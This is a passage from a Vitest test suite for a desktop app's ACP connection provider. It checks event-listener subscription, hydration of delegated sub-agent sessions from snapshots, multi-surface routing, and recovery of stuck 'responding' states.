      h.actions!.setActiveKey("some-other-surface")
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).not.toHaveBeenCalled()

      // Reported as started with the session again, the reducer follows the
      // flag (the backend keeps a handed-over one off): an idle connection
      // like any other.
      emitAcpEvent(handlers, {
        seq: 4,
        connection_id: "spawned-conn",
        type: "remote_control",
        remote_control: { session_url: SESSION_URL, at_startup: true },
      })
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })
})

describe("global acp://event listener is mount-once", () => {
  // Regression guard for the duplicated-reply report: `handleMappedEvent`
  // closes over the i18n `t` / `tChat`, so if the global listener effect
  // depends on its identity, every provider re-render tears the Tauri
  // subscription down and re-registers it. Both `listen` and `unlisten` are
  // async IPC, so that churn leaves two listeners live at once and each
  // envelope is delivered twice. The handler must be reached through a
  // latest-ref instead, so the subscription is registered exactly once.

  function mountDesktop() {
    return render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
  }

  beforeEach(() => {
    // Desktop firehose path — the web/attach transport skips this effect.
    h.eventStreamValue = null
    h.desktopUnsubscribe.mockClear()
    vi.mocked(subscribeDesktopAcpEvents).mockClear()
  })

  it("subscribes exactly once across provider re-renders", async () => {
    const { rerender } = mountDesktop()
    await act(async () => {})

    expect(vi.mocked(subscribeDesktopAcpEvents)).toHaveBeenCalledTimes(1)

    for (let i = 0; i < 3; i++) {
      await act(async () => {
        rerender(
          <AcpConnectionsProvider>
            <Probe />
          </AcpConnectionsProvider>
        )
      })
    }

    expect(vi.mocked(subscribeDesktopAcpEvents)).toHaveBeenCalledTimes(1)
    // Never torn down while mounted — no window with two live listeners.
    expect(h.desktopUnsubscribe).not.toHaveBeenCalled()
  })

  it("keeps delivering events through the surviving listener after re-renders", async () => {
    // Guards the other half of the fix: the one subscription that survives
    // must still route, and each delta must land exactly once (the reported
    // symptom was doubled text). Note this canNOT distinguish an old from a
    // new `t` closure — the suite's mocked translator returns the key
    // verbatim, so both produce identical output. Ref freshness itself rests
    // on the sync effect running every render; what this catches is a dead,
    // detached, or wrongly-frozen handler.
    const { rerender } = mountDesktop()
    await act(async () => {})

    await act(async () => {
      // No conversationId → skip discovery → owner spawn (acpConnect).
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    await act(async () => {
      rerender(
        <AcpConnectionsProvider>
          <Probe />
        </AcpConnectionsProvider>
      )
    })

    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            seq: 1,
            connection_id: "spawned-conn",
            type: "status_changed",
            status: "prompting",
          } as EventEnvelope,
          {
            seq: 2,
            connection_id: "spawned-conn",
            type: "content_delta",
            text: "你好",
          } as EventEnvelope,
        ])
      )
      h.runAnimationFrame()
    })

    const live = h.store!.getConnection(TAB)!.liveMessage
    const text = (live!.content as Array<{ type: string; text?: string }>)
      .filter((b) => b.type === "text")
      .map((b) => b.text ?? "")
      .join("")
    expect(text).toBe("你好")
  })

  it("unsubscribes on unmount", async () => {
    const { unmount } = mountDesktop()
    await act(async () => {})

    expect(vi.mocked(subscribeDesktopAcpEvents)).toHaveBeenCalledTimes(1)
    unmount()
    expect(h.desktopUnsubscribe).toHaveBeenCalledTimes(1)
  })
})

describe("delegation-child attach: mid-turn hydration", () => {
  // A work-task session viewer attaches to a turn that is ALREADY running.
  // On desktop the `acp://event` firehose carries only FUTURE events, so
  // without a snapshot the child sits at DELEGATION_CHILD_ATTACH's synthetic
  // "connected" with an empty live message — the viewer shows a stale
  // persisted transcript and never streams. Real delegation children attach
  // at spawn time and must NOT pay for a snapshot fetch.
  const CHILD = "task-conn-1"

  function attachChild(hydrate: boolean) {
    h.actions!.attachDelegationChild({
      connectionId: CHILD,
      parentConnectionId: CHILD,
      parentToolUseId: "work-task-9",
      agentType: "claude_code",
      hydrate,
    })
  }

  beforeEach(() => {
    // Desktop firehose path (the web attach protocol always opens with a
    // snapshot, so the gap this covers is desktop-only).
    h.eventStreamValue = null
    h.subscribe.mockClear()
    h.acpGetSessionSnapshot.mockResolvedValue({
      connection_id: CHILD,
      event_seq: 7,
    })
    h.denormalizeSnapshot.mockReturnValue({
      connectionId: CHILD,
      status: "prompting",
      sessionId: "sess-child",
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: null,
      pendingPermission: null,
      pendingAskQuestion: null,
      pendingUserMessage: null,
      pendingPlanApproval: null,
      promptCapabilities: null,
      selectorsReady: false,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      lastError: null,
      eventSeq: 7,
      activeDelegations: [],
      delegatedChildren: [],
    })
  })

  it("hydrates the in-flight turn, then routes later firehose events", async () => {
    await mountProvider()

    await act(async () => {
      attachChild(true)
    })
    await act(async () => {})

    expect(h.acpGetSessionSnapshot).toHaveBeenCalledWith(CHILD)
    // The load-bearing bit: "prompting" is what makes the read-only viewer
    // render the live stream instead of a settled transcript.
    expect(h.store!.getConnection(CHILD)?.status).toBe("prompting")
    expect(h.store!.getConnection(CHILD)?.lastAppliedSeq).toBe(7)

    // Reverse-map routing is installed AFTER hydration, so post-snapshot
    // events still land (and pre-snapshot ones are deduped by seq).
    act(() => {
      h.emitDesktopBatch({
        batch_id: 1,
        events: [
          {
            seq: 8,
            connection_id: CHILD,
            type: "content_delta",
            text: "hi",
          } as EventEnvelope,
        ],
      })
      h.runAnimationFrame()
    })
    expect(h.store!.getConnection(CHILD)?.lastAppliedSeq).toBe(8)
  })

  it("re-seeds delegation bindings the hydrated snapshot carries", async () => {
    // `delegation_started` is transient — never in the snapshot's event set and
    // never replayed — so a viewer opening onto a turn that already delegated
    // establishes no binding unless the snapshot's `active_delegations` is
    // fanned out. Without this the work-task dialog's sub-agent cards lose
    // their agent icon/label, the child's live sub-stream and the "待批准"
    // badge. The other three snapshot consumers already did this; the desktop
    // hydrate branch did not.
    const active = [
      {
        parent_tool_use_id: "toolu_child",
        child_connection_id: "child-conn",
        child_conversation_id: 4242,
        agent_type: "codex" as const,
        task_preview: "review the diff",
        task_id: "task-1",
      },
    ]
    h.denormalizeSnapshot.mockReturnValue({
      connectionId: CHILD,
      status: "prompting",
      sessionId: "sess-child",
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: null,
      pendingPermission: null,
      pendingAskQuestion: null,
      pendingUserMessage: null,
      pendingPlanApproval: null,
      promptCapabilities: null,
      selectorsReady: false,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      lastError: null,
      eventSeq: 7,
      activeDelegations: active,
      delegatedChildren: [],
    })
    await mountProvider()

    await act(async () => {
      attachChild(true)
    })
    await act(async () => {})

    expect(h.buildDelegationSeedEnvelopes).toHaveBeenCalledWith(
      CHILD,
      active,
      7
    )
  })

  it("does not seed when the child detached while the snapshot was in flight", async () => {
    let resolveSnapshot: (v: unknown) => void = () => {}
    h.acpGetSessionSnapshot.mockImplementation(
      () =>
        new Promise((res) => {
          resolveSnapshot = res
        })
    )
    await mountProvider()

    await act(async () => {
      attachChild(true)
    })
    await act(async () => {
      h.actions!.detachDelegationChild(CHILD)
    })
    await act(async () => {
      resolveSnapshot({ connection_id: CHILD, event_seq: 7 })
    })
    await act(async () => {})

    expect(h.buildDelegationSeedEnvelopes).not.toHaveBeenCalled()
  })

  it("skips the snapshot for a spawn-time child attach", async () => {
    await mountProvider()

    await act(async () => {
      attachChild(false)
    })
    await act(async () => {})

    expect(h.acpGetSessionSnapshot).not.toHaveBeenCalled()
    expect(h.store!.getConnection(CHILD)?.status).toBe("connected")
  })

  it("does not hydrate or route a child detached while the snapshot is in flight", async () => {
    let resolveSnapshot: (v: unknown) => void = () => {}
    h.acpGetSessionSnapshot.mockImplementation(
      () =>
        new Promise((res) => {
          resolveSnapshot = res
        })
    )
    await mountProvider()

    await act(async () => {
      attachChild(true)
    })
    await act(async () => {
      h.actions!.detachDelegationChild(CHILD)
    })
    await act(async () => {
      resolveSnapshot({ connection_id: CHILD, event_seq: 7 })
    })
    await act(async () => {})

    // The viewer is gone: no resurrected connection state, and the firehose
    // must not be routing to a contextKey nobody is watching.
    expect(h.store!.getConnection(CHILD)).toBeUndefined()
    act(() => {
      h.emitDesktopBatch({
        batch_id: 1,
        events: [
          {
            seq: 8,
            connection_id: CHILD,
            type: "content_delta",
            text: "hi",
          } as EventEnvelope,
        ],
      })
      h.runAnimationFrame()
    })
    expect(h.store!.getConnection(CHILD)).toBeUndefined()
  })
})

// A sub-agent that is ALREADY parked on the user when this window attaches:
// reloading the desktop webview, or opening the parent conversation in a
// second window, while a delegated child waits on a permission. The parent's
// snapshot re-seeds the binding, and the child is attached mid-turn — so, like
// any mid-turn attach on the desktop firehose (which only carries FUTURE
// events), it has to be hydrated from its own snapshot. Otherwise its pending
// permission never reaches this window: the status card says "awaiting
// approval" and there is nothing anywhere to approve with (#973). The two
// providers are wired together for real here — the seed travels through
// `DelegationProvider` back into `attachDelegationChild`.
describe("desktop: a sub-agent already parked when this window attaches", () => {
  const PARENT = "owner-conn"
  const CHILD = "child-conn"
  const ACTIVE = {
    parent_tool_use_id: "toolu_delegate",
    child_connection_id: CHILD,
    child_conversation_id: 4242,
    agent_type: "codex" as const,
    task_preview: "run the migration",
    task_id: "task-1",
  }

  function mountWithDelegations() {
    render(
      <AcpConnectionsProvider>
        <DelegationProvider>
          <Probe />
        </DelegationProvider>
      </AcpConnectionsProvider>
    )
  }

  beforeEach(async () => {
    h.eventStreamValue = null
    h.subscribe.mockClear()
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: PARENT,
      event_seq: 5,
    })
    h.acpGetSessionSnapshot.mockImplementation(async (id: string) => ({
      connection_id: id,
      event_seq: id === PARENT ? 5 : 9,
    }))
    h.denormalizeSnapshot.mockImplementation(
      (wire: { connection_id: string }) =>
        wire.connection_id === PARENT
          ? {
              ...snapshotBase(),
              connectionId: PARENT,
              status: "prompting",
              eventSeq: 5,
              activeDelegations: [ACTIVE],
              delegatedChildren: [],
            }
          : {
              ...snapshotBase(),
              connectionId: CHILD,
              status: "prompting",
              eventSeq: 9,
              pendingPermission: {
                request_id: "req-1",
                tool_call: { title: "Run bash", kind: "execute" },
                options: [
                  { option_id: "allow", name: "Allow", kind: "allow_once" },
                ],
              },
            }
    )
    const actual = await vi.importActual<
      typeof import("@/lib/delegation-seed")
    >("@/lib/delegation-seed")
    h.buildDelegationSeedEnvelopes.mockImplementation(
      actual.buildDelegationSeedEnvelopes as never
    )
  })

  afterEach(() => {
    h.buildDelegationSeedEnvelopes.mockImplementation(() => [])
    h.denormalizeSnapshot.mockReset()
  })

  it("hydrates the re-seeded child, so its pending permission reaches this window", async () => {
    mountWithDelegations()
    await act(async () => {})

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    // The child's own snapshot fetch resolves on a later tick.
    await act(async () => {})
    await act(async () => {})

    expect(h.acpGetSessionSnapshot).toHaveBeenCalledWith(CHILD)
    const child = h.store!.getConnection(CHILD)
    expect(child?.isDelegationChild).toBe(true)
    expect(child?.pendingPermission?.request_id).toBe("req-1")
  })
})

// A desktop surface that hydrates from a snapshot routes its connection only
// once the snapshot is in. When ANOTHER surface already routes that connection,
// the firehose hands whatever arrives meanwhile to that surface alone — nothing
// is left in the unmapped buffer — so the hydrating one must keep it itself,
// or a permission raised in that window never reaches it.
describe("desktop: hydrating a connection another surface already routes", () => {
  const CONN = "conn-shared"
  const seen: EventEnvelope[] = []

  function SubscriberProbe() {
    useAcpEvent((envelope) => {
      seen.push(envelope)
    })
    return null
  }

  function mountDesktop() {
    render(
      <AcpConnectionsProvider>
        <Probe />
        <SubscriberProbe />
      </AcpConnectionsProvider>
    )
  }

  function firehose() {
    return emitDesktopEnvelope
  }

  function patchAt(eventSeq: number) {
    return {
      ...snapshotBase(),
      connectionId: CONN,
      status: "prompting",
      eventSeq,
    }
  }

  /** The next snapshot fetch, held until the test releases it. */
  function holdNextSnapshot() {
    let release: () => void = () => {}
    h.acpGetSessionSnapshot.mockImplementationOnce(
      () =>
        new Promise((resolve) => {
          release = () => resolve({ connection_id: CONN, event_seq: 5 })
        })
    )
    return () => release()
  }

  /** OS notifications raised for a permission request. */
  function permissionNotifications() {
    return (h.notifyDesktop.mock.calls as unknown as unknown[][]).filter(
      (call) => call[0] === "permission_request"
    ).length
  }

  const permissionRequest = {
    seq: 6,
    connection_id: CONN,
    type: "permission_request",
    request_id: "req-late",
    tool_call: { toolCallId: "call_1", title: "Run bash", kind: "execute" },
    options: [],
  } as unknown as EventEnvelope

  beforeEach(() => {
    h.eventStreamValue = null
    seen.length = 0
    h.subscribe.mockClear()
    h.notifyDesktop.mockClear()
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: CONN,
      event_seq: 5,
    })
    h.acpGetSessionSnapshot.mockResolvedValue({
      connection_id: CONN,
      event_seq: 5,
    })
    h.denormalizeSnapshot.mockReturnValue(patchAt(5))
  })

  afterEach(() => {
    h.denormalizeSnapshot.mockReset()
  })

  it("keeps for a re-attaching sub-agent what a tab on its conversation got meanwhile", async () => {
    mountDesktop()
    await act(async () => {})
    // A tab is open on the sub-agent's own conversation…
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.store!.getConnection(TAB)!.isViewer).toBe(true)

    // …when its delegation re-attaches mid-turn, and the child raises a
    // permission while that snapshot is still in flight.
    const release = holdNextSnapshot()
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CONN,
        parentConnectionId: "parent-conn",
        parentToolUseId: "toolu_delegate",
        agentType: "codex",
        hydrate: true,
      })
    })
    act(() => {
      firehose()(permissionRequest)
    })
    expect(h.store!.getConnection(TAB)!.pendingPermission?.request_id).toBe(
      "req-late"
    )
    await act(async () => {
      release()
    })

    const child = h.store!.getConnection(CONN)!
    expect(child.isDelegationChild).toBe(true)
    expect(child.pendingPermission?.request_id).toBe("req-late")
    expect(child.lastAppliedSeq).toBe(6)
    // One envelope, one notification and one subscriber delivery — the
    // catch-up is the second surface's copy, not a second event.
    expect(permissionNotifications()).toBe(1)
    expect(seen.filter((e) => e.type === "permission_request")).toHaveLength(1)
  })

  it.each(["detach", "disconnectAll"] as const)(
    "ignores a late snapshot after %s and reattach to the same connection",
    async (teardown) => {
      mountDesktop()
      await act(async () => {})
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
      })
      h.denormalizeSnapshot.mockImplementation(
        (snapshot: { event_seq: number }) => ({
          ...patchAt(snapshot.event_seq),
          status: snapshot.event_seq === 20 ? "connected" : "prompting",
        })
      )
      const oldSnapshot = holdNextSnapshot()
      const attach = () =>
        h.actions!.attachDelegationChild({
          connectionId: CONN,
          parentConnectionId: "parent-conn",
          parentToolUseId: "toolu_delegate",
          agentType: "codex",
          hydrate: true,
        })
      act(attach)
      await act(async () => {
        if (teardown === "detach") h.actions!.detachDelegationChild(CONN)
        else await h.actions!.disconnectAll()
      })
      h.acpGetSessionSnapshot.mockResolvedValue({
        connection_id: CONN,
        event_seq: 20,
      })
      act(attach)
      await act(async () => {})
      expect(h.store!.getConnection(CONN)?.lastAppliedSeq).toBe(20)
      expect(h.store!.getConnection(CONN)?.status).toBe("connected")

      await act(async () => oldSnapshot())
      expect(h.store!.getConnection(CONN)?.lastAppliedSeq).toBe(20)
      expect(h.store!.getConnection(CONN)?.status).toBe("connected")
    }
  )

  it("keeps another hydrating viewer's backlog when a child closes", async () => {
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const childSnapshot = holdNextSnapshot()
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CONN,
        parentConnectionId: "parent-conn",
        parentToolUseId: "toolu_delegate",
        agentType: "codex",
        hydrate: true,
      })
    })
    const viewerSnapshot = holdNextSnapshot()
    const viewerKey = "conv-2-claude_code-43"
    let connecting: Promise<void> = Promise.resolve()
    act(() => {
      connecting = h.actions!.connect(
        viewerKey,
        "claude_code",
        "/tmp/x",
        "sess-2",
        43
      )
    })
    await act(async () => {})
    act(() => {
      h.actions!.detachDelegationChild(CONN)
      firehose()(permissionRequest)
    })
    await act(async () => {
      viewerSnapshot()
      await connecting
    })
    expect(
      h.store!.getConnection(viewerKey)?.pendingPermission?.request_id
    ).toBe("req-late")
    expect(h.store!.getConnection(viewerKey)?.lastAppliedSeq).toBe(6)
    await act(async () => childSnapshot())
    // The viewer's canonical row is the backend connection id. Detaching
    // the child must not turn that viewer back into a delegation child.
    expect(h.store!.getConnection(CONN)?.isDelegationChild).toBe(false)
    expect(h.store!.getConnection(CONN)?.isViewer).toBe(true)
    expect(h.store!.getConnection(CONN)?.pendingPermission?.request_id).toBe(
      "req-late"
    )
  })

  it.each(["disconnect", "unmount"] as const)(
    "settles a desktop viewer attach on %s before its native snapshot replies",
    async (teardown) => {
      const view = render(
        <AcpConnectionsProvider>
          <Probe />
        </AcpConnectionsProvider>
      )
      await act(async () => {})
      act(() => {
        h.actions!.attachDelegationChild({
          connectionId: CONN,
          parentConnectionId: "parent-conn",
          parentToolUseId: "toolu_delegate",
          agentType: "codex",
        })
      })
      const release = holdNextSnapshot()
      let connecting: Promise<void> = Promise.resolve()
      let settled = false
      act(() => {
        connecting = h
          .actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
          .then(() => {
            settled = true
          })
      })
      await act(async () => {})
      expect(h.acpGetSessionSnapshot).toHaveBeenCalledTimes(1)
      try {
        await act(async () => {
          if (teardown === "disconnect") await h.actions!.disconnect(TAB)
          else view.unmount()
        })
        expect(settled).toBe(true)
        expect(h.store!.getConnectPending(TAB)).toBeUndefined()
        if (teardown === "disconnect") {
          // A closed tab can be opened again while the old native request is
          // still pending; its connect marker must not block the replacement.
          await act(async () => {
            await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
          })
          expect(h.acpGetSessionSnapshot).toHaveBeenCalledTimes(2)
          expect(h.store!.getConnection(TAB)?.isViewer).toBe(true)
        }
        expect(h.acpDisconnect).not.toHaveBeenCalled()
      } finally {
        await act(async () => {
          release()
          await connecting
        })
      }
    }
  )

  it("does not replay a queued viewer connect after provider unmount", async () => {
    const view = render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {})
    const release = holdNextSnapshot()
    let connecting: Promise<void> = Promise.resolve()
    let settled = false
    act(() => {
      connecting = h
        .actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
        .then(() => {
          settled = true
        })
    })
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/next", "sess-2", 43)
    })
    try {
      view.unmount()
      await act(async () => {})
      expect(settled).toBe(true)
      expect(h.acpFindConnectionForConversation).toHaveBeenCalledTimes(1)
      expect(h.acpGetSessionSnapshot).toHaveBeenCalledTimes(1)
      expect(h.acpConnect).not.toHaveBeenCalled()
    } finally {
      await act(async () => {
        release()
        await connecting
      })
    }
  })

  it("handles a late native rejection after child hydration is cancelled", async () => {
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    let rejectSnapshot: (error: Error) => void = () => {}
    h.acpGetSessionSnapshot.mockImplementationOnce(
      () =>
        new Promise((_, reject) => {
          rejectSnapshot = reject
        })
    )
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CONN,
        parentConnectionId: "parent-conn",
        parentToolUseId: "toolu_delegate",
        agentType: "codex",
        hydrate: true,
      })
    })
    act(() => h.actions!.detachDelegationChild(CONN))
    await act(async () => {})
    h.denormalizeSnapshot.mockClear()
    await act(async () => rejectSnapshot(new Error("late native reply")))
    expect(h.denormalizeSnapshot).not.toHaveBeenCalled()
    // The tab's viewer is the canonical row for this connection. A late
    // rejection must not turn it back into a delegation child.
    expect(h.store!.getConnection(CONN)?.isDelegationChild).toBe(false)
    expect(h.store!.getConnection(TAB)?.isViewer).toBe(true)
  })

  it("does not convert a cancelled viewer snapshot after the tab closes", async () => {
    mountDesktop()
    await act(async () => {})
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CONN,
        parentConnectionId: "parent-conn",
        parentToolUseId: "toolu_delegate",
        agentType: "codex",
      })
    })
    const release = holdNextSnapshot()
    let connecting: Promise<void> = Promise.resolve()
    act(() => {
      connecting = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1",
        42
      )
    })
    await act(async () => {})
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    h.denormalizeSnapshot.mockClear()
    await act(async () => {
      release()
      await connecting
    })
    expect(h.denormalizeSnapshot).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.store!.getConnection(CONN)).toBeDefined()
    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("does not convert a pending child snapshot after the provider unmounts", async () => {
    const view = render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {})
    const release = holdNextSnapshot()
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CONN,
        parentConnectionId: "parent-conn",
        parentToolUseId: "toolu_delegate",
        agentType: "codex",
        hydrate: true,
      })
    })
    view.unmount()
    h.denormalizeSnapshot.mockClear()
    await act(async () => release())
    expect(h.denormalizeSnapshot).not.toHaveBeenCalled()
    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("keeps for a tab attaching as a viewer what the sub-agent's card got meanwhile", async () => {
    mountDesktop()
    await act(async () => {})
    // The delegation's child entry already routes the connection, caught
    // up through the snapshot cursor so the next live event is contiguous.
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CONN,
        parentConnectionId: "parent-conn",
        parentToolUseId: "toolu_delegate",
        agentType: "codex",
        hydrate: true,
      })
    })
    await act(async () => {})
    expect(h.store!.getConnection(CONN)?.lastAppliedSeq).toBe(5)

    // …when a tab on the sub-agent's conversation attaches as a viewer, and
    // the permission lands while the tab's snapshot is in flight.
    const release = holdNextSnapshot()
    let connecting: Promise<void> = Promise.resolve()
    act(() => {
      connecting = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1",
        42
      )
    })
    // Discovery resolves; the viewer is now waiting on its snapshot.
    await act(async () => {})
    act(() => {
      firehose()(permissionRequest)
    })
    expect(h.store!.getConnection(CONN)!.pendingPermission?.request_id).toBe(
      "req-late"
    )
    await act(async () => {
      release()
      await connecting
    })

    const tab = h.store!.getConnection(TAB)!
    expect(tab.isViewer).toBe(true)
    expect(tab.pendingPermission?.request_id).toBe("req-late")
    expect(permissionNotifications()).toBe(1)
    expect(seen.filter((e) => e.type === "permission_request")).toHaveLength(1)
  })
})

// ── Stuck-on-"responding" regression suite ────────────────────────────────────
//
// Reported as: run a board task, open its conversation from the sidebar after
// it finished, and the panel streams forever — "responding" in the composer,
// Stop does nothing. The task card's "view session" showed the right state.
//
// Root cause: the desktop firehose reverse map was `connectionId -> contextKey`,
// 1:1, while SEVERAL surfaces can watch one connection (a conversation tab plus
// the work-task transcript viewer, which attaches the task's own connection
// through `attachDelegationChild`, or two split tiles). The last attach stole
// routing; the first detach deleted it. The blinded surface then kept a
// `prompting` ConnectionState that nothing could ever settle — the idle sweep
// skips `prompting`, `connect()` treats any non-terminal status as "already
// connected", and `cancel()` swallowed the backend's "connection not found".
describe("routing survives every surface watching one connection", () => {
  const CHILD_VIEW = "task-conn-1" // transcript viewer: contextKey === connId
  const CONN = "task-conn-1"

  function mountDesktop() {
    return render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
  }

  function firehose() {
    return emitDesktopEnvelope
  }

  beforeEach(() => {
    h.eventStreamValue = null // desktop firehose path
    // The discovered connection is genuinely alive, so its snapshot resolves.
    // (A `null` snapshot means "already gone" and is covered separately.)
    h.acpGetSessionSnapshot.mockResolvedValue({
      connection_id: CONN,
    } as unknown as LiveSessionSnapshot)
    h.denormalizeSnapshot.mockReturnValue({
      connectionId: CONN,
      status: "connected",
      sessionId: null,
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: null,
      pendingPermission: null,
      pendingAskQuestion: null,
      pendingUserMessage: null,
      promptCapabilities: null,
      selectorsReady: false,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      lastError: null,
      eventSeq: 0,
      activeDelegations: [],
      delegatedChildren: [],
    })
  })

  it("keeps the tab streaming after the transcript viewer detaches", async () => {
    // The tab views the task's live connection...
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: CONN,
      event_seq: 0,
    })
    mountDesktop()
    await act(async () => {})

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    // ...as a VIEWER, not an owner: a delegation-child/viewer entry for the same
    // id must never be mistaken for local ownership, or closing the tab would
    // acpDisconnect the connection and kill the running task's agent.
    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)!.isViewer).toBe(true)

    // ...and the task card's transcript dialog opens on the SAME connection.
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CONN,
        parentConnectionId: CONN,
        parentToolUseId: "",
        agentType: "claude_code",
      })
    })

    const onEvent = firehose()
    act(() => {
      onEvent({
        seq: 1,
        connection_id: CONN,
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
    })
    // Both surfaces see the turn — the second attach didn't steal the first's
    // route.
    expect(h.store!.getConnection(TAB)!.status).toBe("prompting")
    expect(h.store!.getConnection(CHILD_VIEW)!.status).toBe("prompting")

    // Closing the dialog must not blind the tab.
    act(() => {
      h.actions!.detachDelegationChild(CONN)
    })
    expect(h.store!.getConnection(CHILD_VIEW)?.isDelegationChild).toBe(false)

    // The turn ends. THIS is the event that used to go missing.
    act(() => {
      onEvent({
        seq: 2,
        connection_id: CONN,
        type: "turn_complete",
        stop_reason: "end_turn",
        mark_awaiting_reply: false,
      } as EventEnvelope)
    })
    expect(h.store!.getConnection(TAB)!.status).toBe("connected")
  })

  it("delivers one envelope to every routed surface exactly once", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: CONN,
      event_seq: 0,
    })
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CONN,
        parentConnectionId: CONN,
        parentToolUseId: "",
        agentType: "claude_code",
      })
    })

    const onEvent = firehose()
    act(() => {
      onEvent({
        seq: 1,
        connection_id: CONN,
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
      onEvent({
        seq: 2,
        connection_id: CONN,
        type: "content_delta",
        text: "hi",
      } as EventEnvelope)
      // Replay of an already-applied seq: deduped per surface, not re-applied.
      onEvent({
        seq: 2,
        connection_id: CONN,
        type: "content_delta",
        text: "hi",
      } as EventEnvelope)
    })
    await act(async () => {
      await new Promise((r) => setTimeout(r, 32))
    })

    const textOf = (key: string) =>
      (
        h.store!.getConnection(key)!.liveMessage!.content as Array<{
          type: string
          text?: string
        }>
      )
        .filter((b) => b.type === "text")
        .map((b) => b.text ?? "")
        .join("")
    expect(textOf(TAB)).toBe("hi")
    expect(textOf(CHILD_VIEW)).toBe("hi")
  })

  it("raises envelope-scoped effects once, not once per surface", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: CONN,
      event_seq: 0,
    })
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CONN,
        parentConnectionId: CONN,
        parentToolUseId: "",
        agentType: "claude_code",
      })
    })
    h.notifyDesktop.mockClear()
    h.requestWindowAttention.mockClear()

    act(() => {
      const onEvent = firehose()
      onEvent({
        seq: 1,
        connection_id: CONN,
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
      onEvent({
        seq: 2,
        connection_id: CONN,
        type: "turn_complete",
        stop_reason: "end_turn",
        mark_awaiting_reply: false,
      } as EventEnvelope)
    })

    // Two surfaces are streaming the same turn; the user must still get ONE
    // "finished responding" notification — and one taskbar request. The store
    // effect, by contrast, is per surface — both leave `prompting`.
    expect(h.notifyDesktop).toHaveBeenCalledTimes(1)
    expect(h.requestWindowAttention).toHaveBeenCalledTimes(1)
    expect(h.requestWindowAttention).toHaveBeenCalledWith("turn_complete")
    expect(h.store!.getConnection(TAB)!.status).toBe("connected")
    expect(h.store!.getConnection(CHILD_VIEW)!.status).toBe("connected")
  })
})

describe("a `prompting` state whose connection is gone can always recover", () => {
  function mountDesktop() {
    return render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
  }

  beforeEach(() => {
    h.eventStreamValue = null
  })

  /** Drive a tab into `prompting` on a connection it owns. */
  async function seedPromptingTab() {
    mountDesktop()
    await act(async () => {})
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const onEvent = emitDesktopEnvelope
    act(() => {
      onEvent({
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      } as EventEnvelope)
    })
    expect(h.store!.getConnection(TAB)!.status).toBe("prompting")
  }

  it("re-opening the conversation revives it instead of returning early", async () => {
